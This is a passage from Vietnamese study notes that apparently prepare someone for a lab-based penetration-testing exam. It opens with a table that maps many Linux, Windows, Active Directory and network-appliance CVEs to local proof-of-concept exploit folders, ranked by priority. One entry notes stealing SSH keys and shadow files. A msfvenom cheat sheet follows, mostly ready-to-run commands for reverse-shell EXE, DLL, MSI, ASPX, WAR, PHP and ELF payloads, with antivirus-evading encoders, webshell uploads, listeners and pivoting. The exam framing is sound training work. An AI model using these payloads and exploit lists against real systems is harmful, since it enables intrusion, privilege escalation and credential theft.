| CVE-2026-43284/43500 DirtyFrag | xfrm-ESP + RxRPC | `PoC/dirtyfrag/`, `PoC/linux-lpe-2026/...` | Cần userns (ESP) |
| CVE-2026-46300 Fragnesia | ESP-in-TCP | `PoC/v12-security-pocs/fragnesia/`, `PoC/CVE-2026-46300/` | Có bản C + Python |
| CVE-2026-43503 DirtyClone | skb clone | `PoC/CVE-2026-43503/` | Cần userns + netns |
| CVE-2026-46331 pedit COW | net/sched act_pedit | `PoC/linux-lpe-2026/pocs/CVE-2026-46331-pedit-cow/` | Ubuntu dùng `--ubuntu` |
| CVE-2026-46333 ptrace | ptrace/pidfd_getfd | `PoC/linux-lpe-2026/pocs/CVE-2026-46333-ptrace/` | Steal SSH key/shadow |
| CVE-2026-64600 RefluXFS | XFS reflink | Không có public exploit | Cần patch/reboot |
| CVE-2026-53264 | net/sched tc_action UAF | Tìm repo STAR Labs | |
| CVE-2026-46215 | DRM GEM UAF | Tìm PoC | |
| CVE-2026-23111 | nftables UAF | Tìm PoC | |
| CVE-2026-43456 | bonding type confusion | Tìm PoC | |
| CVE-2026-64531 OVSwrap | OVS nla_len | Tìm PoC | |
| CVE-2026-98232 USB2Shell | Linux USB | Tìm PoC | |
| PinTheft / Januscape / Bad Epoll | kernel | Tìm PoC | |
| CVE-2024-1086 | kernel 5.14-6.6 | `PoC/CVE-2024-1086/` | Dự phòng |
| CVE-2025-32463 | sudo chroot | `PoC/CVE-2025-32463-sudo-chwoot/` | Dự phòng |

### 2.3 Windows 2026

| CVE / tên | Sản phẩm | PoC offline | Ghi chú |
|---|---|---|---|
| CVE-2026-50656 RoguePlanet | Defender race | `PoC/RoguePlanet/RoguePlanet.exe` | Win10/11, không Server |
| CVE-2026-50343 Dark Elevator | InstallService DLL | `PoC/CVE-2026-50343-InstallService-EoP/` | Win11 25H2 |
| CVE-2026-81963 TrustedHive | CBS COM | `PoC/TrustedHive/bin/` | Win11/Server 2025 |
| CVE-2026-81963 TrustedDpx | CBS + dpx.dll | `PoC/CVE-2026-81963-TrustedDpx/bin/` | Prebuilt mingw |
| CVE-2026-68820 afd.sys | WinSock UAF | `PoC/CVE-2026-PoCs/2026/CVE-2026-68820` | Kiểm tra |
| CVE-2026-85880 ALPC | ALPC heap overflow | `PoC/CVE-2026-PoCs/2026/CVE-2026-85880` | Kiểm tra |
| CVE-2026-21519 DWM | DWM type confusion | `PoC/CVE-2026-PoCs/2026/CVE-2026-21519` | Kiểm tra |
| CVE-2026-33824 IKEEXT | IKEv2 RCE | `PoC/CVE-2026-PoCs/2026/CVE-2026-33824/` | Source C++; cần MSVC |
| CVE-2026-105519 IIS | IIS RCE | `PoC/CVE-2026-PoCs/2026/CVE-2026-105519` | Web |
| CVE-2026-145705 HTTP.sys | Info disclosure | `PoC/CVE-2026-PoCs/2026/CVE-2026-145705` | |
| CVE-2026-56155 ADFS | EoP | `PoC/CVE-2026-PoCs/2026/CVE-2026-56155` | |
| CVE-2026-21510 Windows Shell | Security bypass | `PoC/CVE-2026-PoCs/2026/CVE-2026-21510` | |
| CVE-2026-69328 Windows Storage | Untrusted search path | `PoC/CVE-2026-PoCs/2026/CVE-2026-69328` | |
| CVE-2026-125526 Lock2Win | Windows | `PoC/CVE-2026-PoCs/2026/CVE-2026-125526` | |
| CVE-2026-31099 Microsoft Teams | 1-click RCE | `PoC/CVE-2026-PoCs/2026/CVE-2026-31099` | |
| CVE-2026-45585 YellowKey | WinRE | `PoC/CVE-2026-PoCs/2026/CVE-2026-45585` | |
| CVE-2025-29824 CLFS | CLFS UAF | `PoC/CVE-2025-29824/` | Build MSVC |
| CVE-2025-62215 | Kernel race | `PoC/CVE-2025-62215_Windows_Kernel_PE/` | Build MSVC |
| CVE-2024-30088 | Win32k | (Exploit-Street) | Dự phòng |
| CVE-2023-21768 | afd.sys | (Exploit-Street) | Dự phòng |

### 2.4 Active Directory 2026

| CVE / tên | Sản phẩm | PoC offline | Ghi chú |
|---|---|---|---|
| CVE-2026-54121 Certighost | ADCS | `PoC/CVE-2026-54121/certighost.py` | Cần user domain + ADCS |
| CVE-2026-70229 LDAP Switcheroo | DC LDAP | `PoC/CVE-2026-70229/CVE-2026-70229.py` | Bypass LDAP signing |
| CVE-2025-53779 BadSuccessor | Server 2025 dMSA | `PoC/BadSuccessor-PoC/` | Cần Rubeus + OU right |
| CVE-2025-33073 NTLM Reflection | SMB/NTLM | `PoC/CVE-2025-33073/` | SMB signing off + DNS record |
| CVE-2026-20961 SyncJacking | Entra Connect | Tìm PoC | On-prem AD escalation |
| CVE-2026-56155 ADFS | ADFS EoP | `PoC/CVE-2026-PoCs/2026/CVE-2026-56155` | |
| CVE-2026-133146 PingAM | Ping Identity | Tìm PoC | KEV |
| CVE-2026-54121 | ADCS | `certighost.py` | Đã có |
| ADCS ESC8/ESC1/ESC17 | ADCS | `certipy-ad` | 2025-2026 |

### 2.5 Thiết bị mạng / enterprise (watchlist)

| CVE | Sản phẩm | Loại | Ghi chú |
|---|---|---|---|
| CVE-2026-147577 | FortiManager/FortiAnalyzer | Auth bypass RCE | KEV, chưa PoC |
| CVE-2026-142383 | FortiWeb | Path traversal | PoC |
| CVE-2026-52841 | FortiOS | Auth bypass/RCE | PoC |
| CVE-2026-21344 | FortiGate SSL-VPN | Heap overflow | PoC |
| CVE-2026-35616 | FortiClient EMS | Unauth RCE | PoC |
| CVE-2026-21643 | FortiClient EMS | SQLi | PoC |
| CVE-2026-0300 | PAN-OS Captive Portal | Buffer overflow | PoC |
| CVE-2026-0257 | PAN-OS GlobalProtect | Auth bypass/RCE | PoC |
| CVE-2026-123890/123903/123910/123911 | VMware vCenter/ESXi | Auth bypass/RCE | PoC |
| CVE-2026-59309 | VMware vCenter | Auth bypass | PoC |
| CVE-2026-131530 | Cisco Secure Email | Root RCE | PoC |
| CVE-2026-131524 | Cisco ASA/FTD | Unauth root RCE | PoC |
| CVE-2026-20182 | Cisco SD-WAN | Auth bypass | PoC |
| CVE-2026-20349 | Cisco ASA/FTD | SSL VPN DoS | Mock |
| CVE-2026-49721 | Cisco IOS | Command injection | PoC |
| CVE-2026-22150 | Cisco Identity | Pre-auth command injection | PoC |
| CVE-2026-20262 | Cisco SD-WAN Manager | File creation | PoC |
| CVE-2026-8452 | Citrix NetScaler | SAML heap overflow | PoC |
| CVE-2026-8037 | Kemp LoadMaster | Pre-auth RCE | Mock |
| CVE-2026-155111 | Mitel MiCollab | Insecure default | KEV |
| CVE-2026-146868 | Mitel MiCollab | Upload RCE | KEV |
| CVE-2026-151754 | Barracuda ESG | Command injection | KEV |
| CVE-2026-152079/152070 | Acronis Backup cPanel | LPE | KEV |
| CVE-2026-133146 | PingAM | Privilege escalation | KEV |
| CVE-2026-123903 | vCenter | Auth bypass | KEV |
| CVE-2026-145693 | Exchange | XSS zero-day | KEV |
| CVE-2026-105519 | IIS | RCE | KEV |
| CVE-2026-0300 | PAN-OS | Buffer overflow | KEV |

## 3. CVE 2025/2024 nền tảng phổ biến (dự phòng)

| CVE | Sản phẩm | PoC offline | Ghi chú |
|---|---|---|---|
| CVE-2025-55182 | React Server Components | `PoC/react2shell-poc/` | Next.js/React |
| CVE-2025-29927 | Next.js middleware | header | Bypass auth |
| CVE-2025-24813 | Tomcat | `PoC/CVE-2025-24813/` | Deserialization |
| CVE-2025-49113 | Roundcube | `PoC/CVE-2025-49113/` | Post-auth |
| CVE-2025-32432 | Craft CMS | `PoC/CVE-2025-32432/` | Unauth RCE |
| CVE-2025-31324 | SAP NetWeaver | `PoC/CVE-2025-31324_PoC/` | Unauth upload |
| CVE-2024-4577 | PHP-CGI Windows | `PoC/CVE-2024-4577/` | XAMPP |
| CVE-2024-23897 | Jenkins | `PoC/CVE-2024-23897/` | CLI file read |
| CVE-2024-27198 | TeamCity | `PoC/RCity-CVE-2024-27198/` | Auth bypass |
| CVE-2024-4040 | CrushFTP | `PoC/CrushFTP-CVE-2024-4040-illdeed/` | Auth bypass |
| CVE-2024-4879 | ServiceNow | `PoC/CVE-2024-4879/` | Jelly template |
| CVE-2024-1086 | Linux kernel | `PoC/CVE-2024-1086/` | nf_tables |
| CVE-2025-32463 | sudo | `PoC/CVE-2025-32463-sudo-chwoot/` | chroot |
| CVE-2024-37085 | VMware ESXi | manual | ESX Admins |
| CVE-2024-30088 | Windows kernel | Exploit-Street | |
| CVE-2023-6553 | WordPress Backup Migration | searchsploit/PoC | LFI -> RCE |
| CVE-2023-23752 | Joomla | searchsploit | Info disclosure |
| CVE-2023-4911 | glibc | PoC | Looney Tunables |
| CVE-2023-0386 | overlayfs | PoC | |
| CVE-2023-32233 | nf_tables | PoC | |
| CVE-2021-4034 | PwnKit | PwnKit | Dự phòng |

## 4. CVE 2026 có PoC nhưng chưa tải offline

Tìm nhanh bằng `searchsploit`, `pocindex.io`, `shellcodex.com`, `github.com`:

- CVE-2026-147577 FortiManager (chưa có PoC công khai)
- CVE-2026-145693 Exchange (PoC XSS, chưa patch)
- CVE-2026-105519 IIS (PoC?)
- CVE-2026-0300 PAN-OS
- CVE-2026-131530 Cisco Secure Email
- CVE-2026-131524 Cisco ASA/FTD
- CVE-2026-114938 Java4Shell
- CVE-2026-98232 USB2Shell
- CVE-2026-20961 SyncJacking
- CVE-2026-138442 ServiceNow AI
- CVE-2026-123890/123910/123911 VMware
- CVE-2026-142383 FortiWeb
- CVE-2026-52841 FortiOS
- CVE-2026-55192 Exchange
- CVE-2026-52194 SharePoint
- CVE-2026-59309 vCenter
- CVE-2026-63587 ESXi
- CVE-2026-49721 Cisco IOS
- CVE-2026-22150 Cisco Identity
- CVE-2026-155111/146868 Mitel
- CVE-2026-151754 Barracuda
- CVE-2026-152079/152070 Acronis
- CVE-2026-133146 PingAM

## 5. Ưu tiên cho đề 6 máy (Linux/Windows/AD)

1. **Linux**: CopyFail, DirtyFrag, Fragnesia, DirtyClone, pedit COW, ptrace.
2. **Web Linux**: PHP2Shell, GitLab 85706, Tomcat 34486, WordPress plugin 2026, Craft 32432, Roundcube 49113, Next.js/React2Shell.
3. **Windows web**: NemesIIS, IIS 105519, Exchange 145693, SharePoint 52194.
4. **Windows LPE**: RoguePlanet, Dark Elevator, TrustedHive, TrustedDpx, afd.sys, ALPC, DWM, CLFS.
5. **AD**: Certighost, LDAP Switcheroo, BadSuccessor, NTLM Reflection, ESC8/ESC1/ESC17.
6. **Dự phòng**: CVE-2024-1086, CVE-2025-32463, CVE-2025-55182, CVE-2025-24813, CVE-2024-4577, CVE-2024-23897, CVE-2024-27198, CVE-2024-4040.

## 6. Ghi chú quan trọng

- Nhiều PoC trong `CVE-2026-PoCs` là **scanner/unverified**; đọc code/README trước khi chạy.
- `cve_exps` được kiểm chứng L1/Live nhiều hơn; ưu tiên dùng.
- `linux-lpe-2026` có PoC CopyFail/DirtyFrag/Fragnesia/DirtyClone/pedit/ptrace; dùng bản này cho Linux 2026.
- Luôn chạy `check`/`probe` trước `exploit`.
- Không reboot sau page-cache exploit.
- Xem `17_POC_TUNING_VA_CHAY_OFFLINE.md` để biết sửa tham số và chạy offline.


---
# FILE: 19_MSFVENOM_PAYLOADS.md
---

# 19. MSFVENOM - BUILD PAYLOAD KHAI THÁC

> Mục tiêu: tạo nhanh reverse shell / webshell / DLL / MSI / WAR / ELF cho từng tình huống.
> Tất cả chạy offline trên Kali. Script tự động: `scripts/gen_payloads.sh`.

## 1. Lệnh cơ bản

```bash
msfvenom -l payloads | grep <keyword>
msfvenom -l formats | head -50
msfvenom -l encoders | head -50

msfvenom -p <PAYLOAD> LHOST=<LHOST> LPORT=<LPORT> -f <FORMAT> -o <FILE>
```

- `LHOST`: IP mà target gọi về (Kali / IP tun Ligolo / IP pivot).
- `LPORT`: port listener.
- `-f`: exe, dll, msi, exe-service, ps1, hta-psh, vbs, aspx, war, jsp, elf, raw, base64...
- `-e`: encoder (ví dụ `x64/xor_dynamic`), `-i`: số lần encode.
- `-b`: bad chars (ví dụ `'\x00\x0a\x0d'`).
- `-a x64 --platform windows` nếu cần chỉ rõ.

## 2. Script sinh nhanh

```bash
source /home/kali/OnThi_2026/env.sh
/home/kali/OnThi_2026/scripts/gen_payloads.sh <LHOST> <LPORT>
# output: /home/kali/OnThi_2026/payloads/
```

Script tạo: `win_shell.exe/.dll/.msi/.ps1/.hta/.vbs/.aspx`, `win_shell_service.exe`, `win_shell_encoded.exe`, `win_meterpreter*.exe/.dll`, `linux_shell.elf`, `linux_meterpreter.elf`, `linux_reverse_bash.sh`, `tomcat_shell.war`, `jsp_shell.jsp`, `php_reverse.php`, `python_reverse.py`.

## 3. Windows

### 3.1 EXE reverse shell (stageless)

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o win_shell.exe
```

### 3.2 DLL cho DLL hijacking

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f dll -o evil.dll
```

- Nếu service gọi export cụ thể, dùng C template + mingw (xem `04_WINDOWS_PRIVESC.md`), không dùng DLL msfvenom.
- Kiểm tra: `file evil.dll` -> `PE32+ ... x86-64`.

### 3.3 Service binary (thay binary service)

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe-service -o svc.exe
```

### 3.4 MSI (AlwaysInstallElevated)

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f msi -o evil.msi
```

```cmd
msiexec /quiet /qn /i C:\Windows\Temp\evil.msi
```

### 3.5 PowerShell / HTA / VBS / ASPX

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f ps1 -o shell.ps1
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f hta-psh -o shell.hta
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f vbs -o shell.vbs
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f aspx -o shell.aspx
```

- `.aspx`: upload lên IIS/ASP.NET webroot.
- `.ps1`: chạy `powershell -ep bypass -File shell.ps1`.
- `.hta`: `mshta.exe shell.hta`.
- `.vbs`: `cscript //nologo shell.vbs`.

### 3.6 Meterpreter

```bash
# staged
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o m.exe
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f dll -o m.dll

# stageless
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o m_stageless.exe

# HTTPS
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<LHOST> LPORT=<LPORT> -f exe -o m_https.exe
```

### 3.7 Encoder / né AV cơ bản

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> \
  -e x64/xor_dynamic -i 3 -f exe -o win_shell_encoded.exe
```

- Không đảm bảo bypass Defender; thử nhiều encoder hoặc dùng custom C.
- Có thể dùng `-f raw` rồi nhúng vào loader.

## 4. Linux

### 4.1 ELF

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f elf -o linux_shell.elf
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f elf -o linux_meterpreter.elf
chmod +x linux_shell.elf
```

### 4.2 Bash / Python

```bash
msfvenom -p cmd/unix/reverse_bash LHOST=<LHOST> LPORT=<LPORT> -f raw -o rev.sh
msfvenom -p python/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -o rev.py
```

## 5. Web / Java / PHP

### 5.1 Tomcat WAR

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f war -o shell.war
```

- Deploy qua Tomcat Manager (`/manager/html`) hoặc copy vào `webapps/`.
- Truy cập `http://<IP>:8080/shell/`.

### 5.2 JSP

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -o shell.jsp
```

### 5.3 PHP webshell

```bash
msfvenom -p php/reverse_php LHOST=<LHOST> LPORT=<LPORT> -f raw -o shell.php
```

- Upload lên webroot; truy cập `http://<IP>/shell.php`.

### 5.4 Python

```bash
msfvenom -p python/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -o shell.py
```

## 6. Listener / handler

### 6.1 nc (shell thường)

```bash
nc -lvnp <LPORT>
# hoặc
rlwrap nc -lvnp <LPORT>
```

### 6.2 msfconsole multi/handler

```bash
msfconsole -q
```

```text
use exploit/multi/handler
set PAYLOAD windows/x64/shell_reverse_tcp
set LHOST <LHOST>
set LPORT <LPORT>
set ExitOnSession false
exploit -j
```

Với meterpreter:

```text
set PAYLOAD windows/x64/meterpreter/reverse_tcp
exploit -j
```

Với Linux:

```text
set PAYLOAD linux/x64/shell_reverse_tcp
```

Với Java:

```text
set PAYLOAD java/jsp_shell_reverse_tcp
```

### 6.3 Một dòng

```bash
msfconsole -q -x "use exploit/multi/handler; set PAYLOAD windows/x64/shell_reverse_tcp; set LHOST <LHOST>; set LPORT <LPORT>; set ExitOnSession false; exploit -j"
```

## 7. Chọn payload theo tình huống

| Tình huống | Payload / format |
|---|---|
| Windows thay binary service | `windows/x64/shell_reverse_tcp` + `-f exe-service` |
| Windows DLL hijack | `windows/x64/shell_reverse_tcp` + `-f dll` (hoặc custom C) |
| Windows AlwaysInstallElevated | `-f msi` |
| Windows PowerShell | `-f ps1` |
| Windows HTA | `-f hta-psh` |
| IIS/ASP.NET webshell | `-f aspx` |
| Tomcat Manager | `java/jsp_shell_reverse_tcp` + `-f war` |
| PHP webshell | `php/reverse_php` + `-f raw` |
| Linux ELF | `linux/x64/shell_reverse_tcp` + `-f elf` |
| Linux bash | `cmd/unix/reverse_bash` + `-f raw` |
| Python | `python/meterpreter/reverse_tcp` + `-f raw` |
| Meterpreter | `windows/x64/meterpreter/reverse_tcp` / `reverse_https` |

## 8. Lưu ý LHOST/LPORT qua pivot

- Target gọi trực tiếp Kali: `LHOST=<KALI_IP>`.
- Qua Ligolo: `LHOST=<LIGOLO_TUN_IP>` (nếu target route được) hoặc `LHOST=<PIVOT_IP>` + `listener_add`.
- Qua Chisel/SSH: `LHOST=<PIVOT_IP>` + listener trên pivot (Chisel local forward/SSH `-R`/socat).
- Luôn mở listener trước khi chạy payload.
- Kiểm tra `ip a` để chọn đúng IP.

## 9. Kiểm tra & xử lý lỗi

```bash
file win_shell.exe
file evil.dll
file linux_shell.elf
strings win_shell.exe | grep -i <LHOST>
```

| Lỗi | Xử lý |
|---|---|
| Payload không kết nối | Sai LHOST/LPORT, firewall, target không route tới Kali |
| DLL không load | Thiếu export / sai kiến trúc / service không nạp DLL |
| MSI không chạy | AlwaysInstallElevated chưa bật; chạy đúng quyền |
| WAR không deploy | Sai Tomcat version, manager auth, đường dẫn |
| Shell chết ngay | Dùng `shell_reverse_tcp` (stageless) thay vì staged; kiểm tra handler |
| Defender xóa file | Encode, đổi tên, dùng C custom, hoặc dùng payload khác |

## 10. Ghi nhớ

- `windows/x64/shell_reverse_tcp`: stageless, handler `windows/x64/shell_reverse_tcp`.
- `windows/x64/meterpreter/reverse_tcp`: staged, handler `windows/x64/meterpreter/reverse_tcp`.
- `windows/x64/meterpreter_reverse_tcp`: stageless, handler `windows/x64/meterpreter_reverse_tcp`.
- `-f dll` của msfvenom chỉ có `DllMain`; nếu service cần export, dùng C template + `.def`.
- Luôn lưu payload vào `/home/kali/OnThi_2026/payloads/` và ghi lại LHOST/LPORT.

